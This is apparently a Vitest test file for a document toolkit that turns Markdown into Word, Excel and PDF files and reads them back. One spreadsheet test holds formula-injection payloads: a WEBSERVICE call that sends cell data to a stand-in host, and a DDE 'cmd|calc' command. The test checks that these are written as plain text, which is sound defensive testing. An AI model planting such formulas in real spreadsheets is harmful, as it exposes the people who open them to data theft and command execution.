import { describe, expect, it } from 'vitest';
import { parseMarkdown } from '../../../src/core/documents/markdown';
import { pdfPort } from '../../../src/core/documents/pdf';
import { documentText } from '../../../src/core/documents/read';
import { makeSheet } from '../../../src/core/documents/writeSheet';
import { makeWord } from '../../../src/core/documents/writeWord';
import { readZip } from '../../../src/core/documents/zip';

const text = `# Report
Hello **bold** world <tag> & more.

- one
- two
1. first

| Name | Marks |
|---|---|
| Taha | 91 |

\`\`\`
const a = 1;
\`\`\``;

describe('documents/markdown', () => {
  it('splits words into headings, lists, tables and code', () => {
    expect(parseMarkdown(text).map((b) => b.type)).toEqual([
      'heading',
      'paragraph',
      'bullet',
      'bullet',
      'number',
      'table',
      'code',
    ]);
  });

  it('marks bold words', () => {
    const [block] = parseMarkdown('a **b** c');
    expect(block).toEqual({
      type: 'paragraph',
      runs: [
        { text: 'a ', bold: false },
        { text: 'b', bold: true },
        { text: ' c', bold: false },
      ],
    });
  });
});

describe('documents/writeWord', () => {
  it('writes a Word file that reads back with the same words', async () => {
    const read = await documentText('r.docx', makeWord(text));
    expect(read).toContain('# Report');
    expect(read).toContain('Hello bold world <tag> & more.');
    expect(read).toContain('- one');
    expect(read).toContain('Taha | 91');
    expect(read).toContain('const a = 1;');
  });

  it('has the parts Word needs to open it', () => {
    expect(readZip(makeWord('a')).names).toEqual(
      expect.arrayContaining([
        '[Content_Types].xml',
        '_rels/.rels',
        'word/document.xml',
        'word/styles.xml',
        'word/numbering.xml',
        'word/_rels/document.xml.rels',
      ]),
    );
  });
});

describe('documents/writeSheet', () => {
  it('writes sheets that read back the same', async () => {
    const source = '## Sheet: Marks\nName,Marks\n"Kotwal, Taha",91\nTotal,=SUM(B2:B2)';
    expect(await documentText('m.xlsx', makeSheet(source))).toBe(source);
  });

  it('names the only sheet when none is given, and fixes names Excel refuses', async () => {
    expect(await documentText('m.xlsx', makeSheet('a,b'))).toBe('## Sheet: Sheet1\na,b');
    expect(
      await documentText('m.xlsx', makeSheet('## Sheet: a/b\nx\n## Sheet: a/b\ny')),
    ).toBe('## Sheet: a b\nx\n\n## Sheet: a b 2\ny');
  });

  it('writes a formula that reaches the internet as plain words', () => {
    const sheet = readZip(
      makeSheet('=WEBSERVICE("http://x/"&A1),=HYPERLINK("http://x"),=cmd|calc!A0,=A1+1'),
    ).text('xl/worksheets/sheet1.xml');
    expect(sheet?.match(/<f>/g)).toHaveLength(1);
  });
});

describe('documents/pdf', () => {
  it('makes a PDF whose words can be read back', async () => {
    const { data, replaced } = await pdfPort.make(text);
    expect(replaced).toBe(0);
    const read = await documentText('r.pdf', data, pdfPort);
    expect(read).toContain('Report');
    expect(read).toContain('Hello bold world');
    expect(read).toContain('Taha');
  });

  it('counts letters its font cannot draw instead of failing', async () => {
    const { replaced } = await pdfPort.make('नमस्ते');
    expect(replaced).toBeGreaterThan(0);
  });

  it('keeps a long text over several pages', async () => {
    const { data } = await pdfPort.make(
      Array.from({ length: 200 }, (_, i) => `Line number ${i}`).join('\n\n'),
    );
    expect(await pdfPort.text(data)).toContain('Line number 199');
  });

  it('says so when the bytes are not a PDF', async () => {
    await expect(
      documentText('x.pdf', new TextEncoder().encode('no'), pdfPort),
    ).rejects.toThrow(/PDF could not be read/);
  });
});
